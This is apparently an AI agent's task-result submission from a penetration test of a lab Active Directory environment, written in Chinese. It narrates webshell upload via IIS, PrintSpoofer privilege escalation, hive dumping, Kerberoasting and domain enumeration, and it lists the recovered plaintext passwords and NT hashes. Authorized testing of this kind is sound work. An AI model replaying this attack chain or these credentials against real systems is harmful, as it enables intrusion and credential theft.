# Action Call Record

## Action

- Name: submit_task_result
- Human Readable Thought: 

## Params

```json
{"@action":"submit_task_result","evidence_ids":["cred-valid"],"identifier":"submit_initial_cred_result","summary":"初始凭证获取完成：已获得并验证可用的域用户凭据 NORTH\\sql_svc。\n\n一、入口与提权链（evidence: cred-valid）\n1) 入口点：SRV02 CASTELBLACK(192.168.56.22) IIS 匿名上传。GET /Default.aspx 取 __VIEWSTATE/__EVENTVALIDATION → POST multipart 上传 s1.aspx 到 upload/ → GET /upload/s1.aspx?c=whoami 回显 `iis apppool\\defaultapppool`（hostname=castelblack）。已上报 CRITICAL rce。\n2) 提权：apppool 具 SeImpersonatePrivilege → `C:\\shares\\all\\PrintSpoofer64.exe -c \"cmd /c C:\\shares\\all\\dump.bat\"` → `nt authority\\system`；reg save SAM/SYSTEM/SECURITY 至 \\\\all 共享并取回，secretsdump.py LOCAL 解析。\n3) 凭据产出：\n- LSA 密钥 `_SC_MSSQL$SQLEXPRESS` = `YouWillNotKerboroast1ngMeeeeee`（已上报 HIGH info-exposure）\n- 缓存域登录 DCC2：NORTH/sql_svc、NORTH/robb.stark\n- 机器账户 NORTH\\CASTELBLACK$ NT hash ec6db6533f9e2ce31fa0cb68429f4079 + AES 密钥 + 明文\n- 本地 SAM：Administrator dbd13e1c4e338284ac4e9874f7de6ef4、vagrant e02bc503339d51f71d913c245d35b50b\n\n二、凭据验证（域认证回显）\n- SMB：NORTH\\sql_svc:YouWillNotKerboroast1ngMeeeeee 登录 192.168.56.11 成功，server=WINTERFELL domain=NORTH，可列 ADMIN$/C$/IPC$/NETLOGON/SYSVOL\n- LDAP：同一凭据 NTLM bind 返回 success\n\n三、域枚举成果\n- NORTH 密码策略：lockoutThreshold=5、lockoutDuration=30 分钟、minPwdLength=5、pwdProperties=0（未启用复杂度）、pwdHistoryLength=24\n- 17 个用户对象：administrator(Domain Admins)、eddard.stark(Domain Admins)、robb/catelyn/arya/sansa/rickon/hodor/brandon/jon.snow/samwell.tarly/jeor.mormont/sql_svc/vagrant/krbtgt/guest\n- jeor.mormont 为 SRV02 本地管理员组成员（NORTH\\jeor.mormont）\n- SPN 账户：sansa.stark(HTTP/eyrie)、jon.snow(CIFS+HTTP/thewall，constrained delegation)、sql_svc(MSSQLSvc/castelblack:1433)\n- Kerberoasting：取得 3 个账户 $krb5tgs$23$ 哈希（已上报 WARNING weak-pass）；离线破解未完成，自写 RC4-HMAC 密钥派生以已知口令自检失败，破解移交后续阶段\n\n四、未达成与移交\n- brandon.stark AS-REP 哈希未破解：rockyou 全量 14,343,390 + 417 条 GoT 定制字典无命中（120786 为弱校验误报，已用真实认证证伪）\n- 密码喷洒未执行：已有可用凭据，且 NORTH 锁定阈值 5，风险不必要\n- 后续提权建议：MSSQL 以 sql_svc 登录 SRV02 1433（MSSQLSvc SPN）尝试 sysadmin/EXECUTE AS/链接服务器；jeor.mormont 为 SRV02 本地管理员，可作横向目标\n\n五、已上报风险（本任务新增 3 条）\n- CRITICAL rce @ 192.168.56.22/Default.aspx（匿名 ASPX 上传 RCE）\n- HIGH info-exposure @ 192.168.56.22（LSA 明文 MSSQL 服务账户口令）\n- WARNING weak-pass @ 192.168.56.11（可 Kerberoast 的 SPN 账户 + 约束委派）"}
```

